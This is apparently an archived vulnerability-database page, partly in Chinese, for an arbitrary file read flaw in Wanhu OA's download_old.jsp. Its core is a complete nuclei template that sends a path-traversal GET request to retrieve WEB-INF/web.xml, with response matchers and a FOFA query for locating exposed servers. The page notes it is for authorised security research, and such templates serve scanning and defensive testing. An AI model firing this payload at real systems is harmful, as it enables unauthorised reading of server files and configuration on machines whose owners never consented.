---
title: 'wanhu-download-old-file-read: Wanhu OA download_old.jsp - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: Wanhu OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-download-old-file-read.yaml
biupoc_url: https://poc.biu.life/ti/PzVYAxfkdBxLXwvVHd9_3yQVzqSvsVpp_OxaMhUQ_LINZozPqO-eTVwYXQfvQYpqXnscVOsoWBk88MBox9Yq9MX00alej9U1uOocjY93WQyd6A4_FSgcwnkJ
references:
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_old.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-download_old.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1495070.html
- https://www.saury.net/1235.html
- https://www.hackjie.com/docs/3346.html
- https://qkl.seebug.org/vuldb/ssvid-96189
- https://www.ddpoc.com/DVB-2021-2629.html
- https://vulners.com/seebug/SSV:96189
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://blog.csdn.net/qq_33608000/article/details/136642212
---

# wanhu-download-old-file-read: Wanhu OA download_old.jsp - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PzVYAxfkdBxLXwvVHd9_3yQVzqSvsVpp_OxaMhUQ_LINZozPqO-eTVwYXQfvQYpqXnscVOsoWBk88MBox9Yq9MX00alej9U1uOocjY93WQyd6A4_FSgcwnkJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wanhu OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file download vulnerability in the Wanhu OA download_old.jsp file. An attacker can download any file on the server through the vulnerability.

## PoC

```yaml
id: wanhu-download-old-file-read

info:
  name: Wanhu OA download_old.jsp - Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file download vulnerability in the Wanhu OA download_old.jsp file. An attacker can download any file on the server through the vulnerability.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_old.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/wanhu-oa-download-old-file-read.yaml
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="万户网络-ezOFFICE"
  tags: wanhu,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/defaultroot/download_old.jsp?path=..&name=x&FileName=WEB-INF/web.xml"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<?xml version="
          - "web-app"
          - "display-name"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e4cf725a2dbc778ee14a6abbb3921c360759aea2da320362bb7863f3e0a199d802200ba0326b94400acfc4f09fb096d518043a55f05fcc0fcdfa7b3350be52636ab8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wanhu-download-old-file-read-wanhu-oa-download-old-jsp-arbitrary-file-read.yaml`](../../pocs/2025/2025_wanhu-download-old-file-read-wanhu-oa-download-old-jsp-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-download-old-file-read.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_old.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-download_old.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1495070.html
- https://www.saury.net/1235.html
- https://www.hackjie.com/docs/3346.html
- https://qkl.seebug.org/vuldb/ssvid-96189
- https://www.ddpoc.com/DVB-2021-2629.html
- https://vulners.com/seebug/SSV:96189
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://blog.csdn.net/qq_33608000/article/details/136642212
